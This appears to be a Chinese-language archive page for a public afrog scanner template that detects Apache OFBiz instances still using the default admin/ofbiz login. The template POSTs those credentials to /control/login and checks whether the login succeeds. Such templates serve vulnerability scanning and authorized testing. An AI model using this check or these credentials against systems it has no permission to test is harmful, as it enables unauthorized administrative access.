---
title: 'ofbiz-default-password: Apache OfBiz Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache OfBiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ofbiz-default-password.yaml
biupoc_url: https://poc.biu.life/ti/RCV8PFXvFmLjZ_PJS2edzsT8f3tal1sDsbnLss_vmlLbLH15Vm-o4uOUx8wKOoiAAFqBsHSXpV1wGoesgEcCRXkw73AGsQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
- https://www.tenable.com/plugins/nessus/59246
- https://cwiki.apache.org/confluence/display/OFBIZ/Install+OFBiz+with+MariaDB%2C+Apache2+Proxy+and+SSL
- https://svn-eu.apache.org/repos/asf/ofbiz/tags/REL-16.11.03/README.md.html
- https://nightlies.apache.org/ofbiz/trunk/ofbiz/html5/user-manual.html
- https://github.com/apache/ofbiz/blob/trunk/README.md
- https://stackoverflow.com/questions/46864959/forgot-apache-ofbiz-admin-password
- https://medium.com/@mallah.rajesh/single-and-multi-tenant-setup-of-ofbiz-erp-on-ubuntu-linux-an-walkthrough-for-newbies-d61d3552ad62
- https://nightlies.apache.org/ofbiz/next/ofbiz/pdf/user-manual.pdf
- https://www.vicarius.io/vsociety/posts/apache-ofbiz-authentication-bypass-vulnerability-cve-2023-49070-and-cve-2023-51467
---

# ofbiz-default-password: Apache OfBiz Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RCV8PFXvFmLjZ_PJS2edzsT8f3tal1sDsbnLss_vmlLbLH15Vm-o4uOUx8wKOoiAAFqBsHSXpV1wGoesgEcCRXkw73AGsQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache OfBiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache OfBiz default admin login credentials were detected.

## PoC

```yaml
id: ofbiz-default-password

info:
  name: Apache OfBiz Default Login
  author: pdteam
  severity: high
  verified: false
  description: |-
    Apache OfBiz default admin login credentials were detected.
  reference:
    - https://www.tenable.com/plugins/nessus/105247
  tags: default-login,ofbiz
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /control/login
      body: USERNAME=admin&PASSWORD=ofbiz&FTOKEN=&JavaScriptEnabled=Y
    expression: |
      (response.status == 200 || response.status == 302) && response.body.bcontains(b'ofbiz-pagination-template') && response.body.bcontains(b'<span>Powered by OFBiz</span>') && !response.body.bcontains(b'user login id "admin" has been disabled')
expression: r0()
```

独立文件：[`pocs/2025/2025_ofbiz-default-password-apache-ofbiz-default-login.yaml`](../../pocs/2025/2025_ofbiz-default-password-apache-ofbiz-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ofbiz-default-password.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ofbiz/ofbiz-default-login.yaml
- https://www.tenable.com/plugins/nessus/59246
- https://cwiki.apache.org/confluence/display/OFBIZ/Install+OFBiz+with+MariaDB%2C+Apache2+Proxy+and+SSL
- https://svn-eu.apache.org/repos/asf/ofbiz/tags/REL-16.11.03/README.md.html
- https://nightlies.apache.org/ofbiz/trunk/ofbiz/html5/user-manual.html
- https://github.com/apache/ofbiz/blob/trunk/README.md
- https://stackoverflow.com/questions/46864959/forgot-apache-ofbiz-admin-password
- https://medium.com/@mallah.rajesh/single-and-multi-tenant-setup-of-ofbiz-erp-on-ubuntu-linux-an-walkthrough-for-newbies-d61d3552ad62
- https://nightlies.apache.org/ofbiz/next/ofbiz/pdf/user-manual.pdf
- https://www.vicarius.io/vsociety/posts/apache-ofbiz-authentication-bypass-vulnerability-cve-2023-49070-and-cve-2023-51467
